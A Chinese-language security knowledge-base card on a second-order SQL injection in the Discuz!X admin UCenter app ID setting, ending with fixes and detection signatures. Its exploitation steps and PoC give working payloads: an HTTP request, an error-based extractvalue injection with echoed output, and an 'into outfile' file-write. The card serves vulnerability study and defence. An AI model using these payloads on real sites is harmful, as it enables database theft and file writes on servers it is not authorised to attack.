---
id: web-generic-sqli-discuz-uc-appid-second-order-config-addslashes
title: Discuz 后台 UCenter 应用 ID 二次注入：addslashes 转义写入 config_ucenter.php 后被 PHP 字面量还原丢失，note_exists 拼接触发 SQLi
type: scenario
domain: web
path: web/generic/sqli
technique: discuz-uc-appid-config-second-order-sqli
tags:
- sqli
- php
- discuz
- second-order
- config
- addslashes
- admin
- mysql
cve: []
affected_versions: Discuz!X 全版本（截至 X3.4 R20191201，原文明确）
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1199
  verified_at: '2026-12-14T00:55:16+08:00'
  notes: 已对照原文及全部17张图片核对；后台UCenter设置页、addslashes写入后PHP解析还原、extractvalue报错回显root@localhost、into outfile写文件均与卡片一致；affected_versions按原文全版本截至X3.4 R20191201填写
url: /docs/web/generic/sqli/web-generic-sqli-discuz-uc-appid-second-order-config-addslashes/
draft: false
kb_aliases:
- UC_APPID 二次注入
- Discuz 后台 SQL 注入
- addslashes 配置文件转义丢失
- note_exists 注入
- config_ucenter.php 二次注入
- 配置常量二次注入
---

## 一句话结论

Discuz 后台「站长→UCenter 设置」保存 UCenter 应用 ID 时，值经 addslashes 转义后写入 `config/config_ucenter.php` 的单引号字符串常量；PHP 加载该文件时字符串字面量里的 `\'` 被还原为 `'`，运行时常量 `UC_APPID` 已丢失 SQL 转义；随后 `uc_client/model/base.php` 的 `note_exists()` 把该常量直接拼进 `name='noteexists<UC_APPID>'`，形成后台二次 SQL 注入，可报错注入、写文件（FILE 权限）或拖库。

## 原理

- **第一次落盘（为 PHP 上下文转义）**：后台保存设置时把 `settingnew[uc][appid]` 写回 `config_ucenter.php`，写入前经过 addslashes，文件内容形如
  `define('UC_APPID', '1\' or updatexml(1,concat(0x7e,(select database())),1)');`
  `\'` 让这段内容成为合法的 PHP 单引号字符串——此时转义是为 PHP 语法服务的。
- **转义丢失（PHP 解析还原）**：PHP 加载配置文件时，单引号字符串中的 `\'` 被解析为字面量 `'`，于是运行时 `UC_APPID` 常量的真实值为 `1' or updatexml(...)`——SQL 上下文需要的转义已经不存在。
- **第二次使用（拼进 SQL）**：`updatecache('setting')` 重新加载配置后，`uc_client/model/base.php` 的 `note_exists()` 执行
  `"SELECT value FROM ".UC_DBTABLEPRE."vars WHERE name='noteexists".UC_APPID."'"`
  常量被直接拼进字符串字面量，单引号闭合后即可注入。
- **为什么是二次注入**：注入载荷在「写入配置文件」与「读取常量拼 SQL」两个阶段之间跨越了不同的转义上下文（PHP 字符串 → SQL 字符串），addslashes 只对第一个上下文有效，这是典型的 stored/second-order 注入。
- **利用面**：原文实测报错注入（`extractvalue` 回显 `~root@localhost~`）与 `into outfile` 写文件（`secure_file_priv=/var/lib/mysql-files/` 下写入 1.txt）；需要管理员权限，且写文件依赖 MySQL FILE 权限与路径。

## 触发条件

- Discuz!X 全版本（截至 X3.4 R20191201，原文明确）。
- 攻击者拥有后台管理员权限（能进入 站长 → UCenter 设置）。
- 应用开启错误回显（报错注入）或数据库账号有 FILE 权限且知道可写目录（写文件）。
- 保存设置后触发 `updatecache('setting')`（保存时自动更新缓存）使新配置生效。

## 利用步骤

1. 登录后台，进入 站长 → UCenter 设置，抓取保存请求。
2. 把 `settingnew[uc][appid]` 改为注入载荷，如
   `1' and (extractvalue(1,concat(0x7e,(SELECT user()),0x7e)))#`
   （末尾 `#` 注释掉模板中剩余的 `'`）。
3. 提交保存（提示「当前设置更新成功」），服务端把值转义写入 `config_ucenter.php` 并更新缓存。
4. 触发 `note_exists()`（如访问依赖 UCenter 通知的功能），页面返回 SQL 报错并带出 `XPATH syntax error: '~root@localhost~'`。
5. 需要写文件时把载荷换成 `1' into outfile '/var/lib/mysql-files/1.txt'#`（路径需在 secure_file_priv 允许范围内）。
6. 收尾时把 appid 改回正常值，避免站点功能异常。

## PoC

```http
POST /admin.php?action=setting&operation=uc HTTP/1.1
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="settingnew[uc][appid]"

1' and (extractvalue(1,concat(0x7e,(SELECT user()),0x7e)))#
------x--
```

```text
# 报错回显（原文实测）
SQL:SELECT value FROM [Table]vars WHERE name='noteexists1' and (extractvalue(1,concat(0x7e,(SELECT user()),0x7e)))#
Error:XPATH syntax error: '~root@localhost~'
```

```text
# 写文件变体
settingnew[uc][appid] = 1' into outfile '/var/lib/mysql-files/1.txt'#
```

说明：原文实测保存成功、报错注入与 outfile 写文件均回显；载荷末尾 `#` 用于注释模板中闭合用的引号。仅限授权环境。

## 变体与关联

- [[web-generic-sqli-thinkphp32-where-array-operator-unanchored-injection]]：其它 PHP 框架的二次/配置型注入，可对比入口。
- [[web-php-rce-var-export-stripslashes-config-injection]]：同为「配置写入/读取丢失转义」的代码注入类问题，可对比 PHP 字符串上下文差异。
- [[web-php-discuz-utility-convert-saveconfig-key-injection-webshell]]：Discuz 另一处配置写入注入（数组键换行逃逸注释），本卡是值经常量进入 SQL。
- 变体：同机制可出现在任何「把 addslashes 转义值写入 PHP 字符串常量、再取出拼 SQL」的配置项上；写文件失败时可退回报错注入/布尔盲注逐位取数。
- 边界：后台权限是硬前提；关闭错误回显会失去报错通道；`into outfile` 受 FILE 权限与 secure_file_priv 限制；修复后配置写入使用 var_export 并对 SQL 使用参数化。

## 检测与防御

- **修复**：`note_exists()` 等拼接处改用参数化查询/转义后再拼接；配置写入使用 `var_export`/常量转义，避免 addslashes 兼作跨上下文转义。
- **加固**：后台操作审计；数据库账号最小权限（去掉 FILE）；关闭详细 SQL 报错。
- **检测**：`config_ucenter.php` 等配置文件中出现单引号、`updatexml`/`extractvalue`、`into outfile` 等特征；后台设置请求参数含 SQL 元字符；MySQL 错误日志中的 XPATH/语法错误与非常规 outfile 写入。
